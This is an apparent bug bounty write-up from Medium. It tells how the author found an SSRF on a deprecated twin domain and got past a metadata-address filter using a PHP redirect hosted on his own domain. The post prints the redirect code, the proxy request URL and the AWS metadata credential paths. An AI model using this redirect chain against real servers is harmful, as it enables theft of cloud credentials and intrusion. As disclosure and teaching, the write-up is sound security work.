# A Forgotten Domain, a Hidden SSRF

- **Source URL:** https://medium.com/@rutxploit/a-forgotten-domain-a-hidden-ssrf-how-i-followed-a-gut-feeling-and-hit-gold-2dc17f743c00?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@rutxploit
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 10299)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### 🧠 Just Browsing… or So I Thought

I was scrolling through the support panel of a private bug bounty program on example.com when something subtle grabbed my attention.

There was a video of an admin showing the dashboard. But while watching, I noticed something odd.

Instead of using a standard email like admin@example.com, the admin was using:

📧 admin@freshdomain.com

It hit me instantly:

*“Wait, what’s* ***freshdomain.com****? That’s not their main site… Is this domain still connected to their infrastructure?”*

That small detail started a much bigger story.

### 🔎 The Forgotten Twin: freshdomain.com

Out of curiosity, I opened freshdomain.com.

To my surprise:

- The site looked inactive
- The SSL cert was still valid
- The **server IP matched example.com**
- Some old endpoints were still alive

It was like a forgotten mirror of the main site.

So I wondered:

*“If example.com had SSRF before, maybe this forgotten domain wasn’t patched...”*

### 💥 Finding the Same Bug Again

I started testing the usual suspects and quickly found something juicy:

https://freshdomain.com/api/get/proxy?url=

This looked familiar. I had seen this exact path in a **previous SSRF report on example.com** Disclosed report .

It felt like someone **copied the code**, left it on this old domain, and never patched it.

So I tried the AWS metadata trick:

?url=http://169.254.169.254

❌ Blocked.

Good. They had some protection.

### 🔁 The Trick: Chained Redirects

I remembered a technique that’s worked before — **HTTP redirect chaining**.

I hosted a PHP file on my own domain that redirects like this:php

\<?php

header('Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/aws-opsworks-ec2-role', true, 303);

?>

Then I hit:

https://freshdomain.com/api/get/proxy?url=http://mydomain.com/redirect.php

And… 💥 it worked!

The server followed the redirect and **leaked AWS EC2 metadata**.

### ☁️ What I Accessed

Once the redirect trick worked, I was able to access:

\- /latest/meta-data/instance-id

- /latest/meta-data/ami-id

- /latest/meta-data/hostname

- /latest/meta-data/iam/security-credentials/

Yes — the server responded with real IAM role data, confirming that:

- SSRF was successful
- The server had **no egress protection**
- The internal metadata was **exposed to the attacker**

This type of vulnerability could easily lead to **cloud takeover** in other cases if the IAM role had wide privileges.

### 🔒 Why This Was Critical (In My View)

In a cloud environment like AWS, metadata SSRF is more than just a bug:

- You can steal **temporary AWS credentials**
- You can move laterally to other services
- You can pivot internally to RDS, Lambda, or even secrets

I wrote up my findings carefully, showing:

- Payloads
- Redirect-based bypass
- Metadata outputs
- Security risks in cloud-native apps

### 📉 The Disappointing Response

After waiting for a while, I got a response.

They accepted the SSRF bug.

But they marked it as **medium severity** and awarded **only $500**.

Their reasoning?

*“The metadata exposed via the IAM role is not sensitive and does not allow access to any privileged resources.”*

They also mentioned:

- The role had limited permissions
- No further escalation was possible from what was accessed
- The affected domain was deprecated (not actively used anymore)

### ⚖️ My Take

Even if the credentials weren’t powerful, this was **a valid SSRF to cloud metadata** on production infra.

- **A single role change** could’ve turned this from low → critical.
- It proved **poor filter implementation** and **lack of egress control**.
- It exposed how **inactive domains** can still be dangerous.
